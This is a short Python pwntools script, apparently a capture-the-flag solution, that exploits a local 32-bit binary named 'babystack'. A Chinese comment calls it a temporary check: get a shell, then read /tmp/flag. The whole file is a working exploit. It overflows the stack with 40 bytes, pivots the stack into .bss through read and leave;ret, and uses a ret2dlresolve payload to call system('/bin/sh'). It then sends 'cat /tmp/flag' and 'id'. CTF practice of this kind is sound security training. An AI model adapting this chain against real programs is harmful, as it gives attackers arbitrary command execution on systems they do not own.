#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 临时验证脚本：本地跑 exploit -> 拿 shell -> cat /tmp/flag，非交互抓取输出
from pwn import *

context.binary = elf = ELF("./babystack")
context.arch = "i386"
context.log_level = "info"

read_plt = elf.plt["read"]
bss      = elf.bss()
plt0     = elf.get_section_by_name(".plt").header.sh_addr
STACK_ADDR = bss + 0x800
DATA_ADDR  = bss + 0x900

dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"], data_addr=DATA_ADDR)
rop = ROP(elf)
rop.ret2dlresolve(dlresolve)
chain = rop.chain()
leave_ret = 0x8048455

stage2  = p32(0) + chain
stage2 += b"\x90" * (DATA_ADDR - (STACK_ADDR + len(stage2)))
stage2 += dlresolve.payload

stage1 = b"A" * 40 + p32(STACK_ADDR) + p32(read_plt) + p32(leave_ret) \
         + p32(0) + p32(STACK_ADDR) + p32(len(stage2))

io = process("./babystack")
io.send(stage1)
io.send(stage2)
sleep(0.3)
io.sendline(b"cat /tmp/flag")
io.sendline(b"id")
io.sendline(b"exit")
out = io.recvall(timeout=3)
print(out.decode("latin1", "replace"))
